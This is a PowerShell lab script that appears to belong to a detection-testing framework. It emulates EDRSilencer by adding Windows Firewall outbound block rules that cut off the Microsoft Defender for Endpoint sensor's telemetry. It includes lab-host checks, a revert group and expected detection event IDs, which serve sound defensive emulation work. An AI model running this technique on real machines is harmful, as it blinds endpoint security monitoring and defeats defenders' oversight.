<#
.SYNOPSIS
    KP-SILENCE-WFP: blocks the MDE sensor's outbound traffic with Windows Firewall rules on a
    Daredevil lab VM.

.DESCRIPTION
    Emulates EDRSilencer-style silencing (T1562.001) with the built-in New-NetFirewallRule
    cmdlet only: one outbound Block rule per sensor binary, all in one rule group so revert.ps1
    can remove exactly what was added. No WFP API tooling is used. The firewall service turns
    each rule into WFP filters, which should log Security 5447 (DD-003, VERIFY-IN-LAB), and the
    sensor's telemetry stops reaching the cloud (DD-002, DD-001).

    Refuses to run anywhere but a marked lab host.

.PARAMETER Program
    Full paths of the binaries to cut off. Defaults to the MDE sensor and its cloud proxy.

.PARAMETER Group
    Firewall rule group that tags every rule this script creates.

.EXAMPLE
    .\emulate.ps1 -WhatIf
#>
[CmdletBinding(SupportsShouldProcess)]
param(
    [string[]] $Program = @(
        (Join-Path $env:ProgramFiles 'Windows Defender Advanced Threat Protection\MsSense.exe'),
        (Join-Path $env:ProgramFiles 'Windows Defender Advanced Threat Protection\SenseCncProxy.exe')
    ),
    [string] $Group = 'Daredevil Kingpin KP-SILENCE-WFP'
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'
if (-not (Get-Command Assert-LabHost -ErrorAction SilentlyContinue)) {
    . (Join-Path $PSScriptRoot '..\..\tools\LabCommon.ps1')
}

function Invoke-KpSilenceWfp {
    [CmdletBinding(SupportsShouldProcess)]
    param(
        [Parameter(Mandatory)][string[]] $Program,
        [Parameter(Mandatory)][string] $Group
    )
    Assert-LabHost
    $missing = @($Program | Where-Object { -not (Test-Path -Path $_) })
    if ($missing.Count -gt 0) { throw "Binary not found: $($missing -join ', ')" }

    $created = @()
    foreach ($path in $Program) {
        $name = "Daredevil KP-SILENCE-WFP $(Split-Path -Path $path -Leaf)"
        if (-not $PSCmdlet.ShouldProcess($path, 'Block outbound traffic with a Windows Firewall rule')) { continue }
        New-NetFirewallRule -DisplayName $name -Group $Group -Direction Outbound -Action Block -Program $path | Out-Null
        $created += $name
    }
    if ($created.Count -gt 0) {
        Write-LabLog "Added $($created.Count) outbound block rule(s) (expect Security 5447, DD-003; then DD-002/DD-001)"
    }
    [pscustomobject]@{ Technique = 'KP-SILENCE-WFP'; Group = $Group; Rules = $created }
}

if ($MyInvocation.InvocationName -ne '.') {
    Invoke-KpSilenceWfp -Program $Program -Group $Group
}
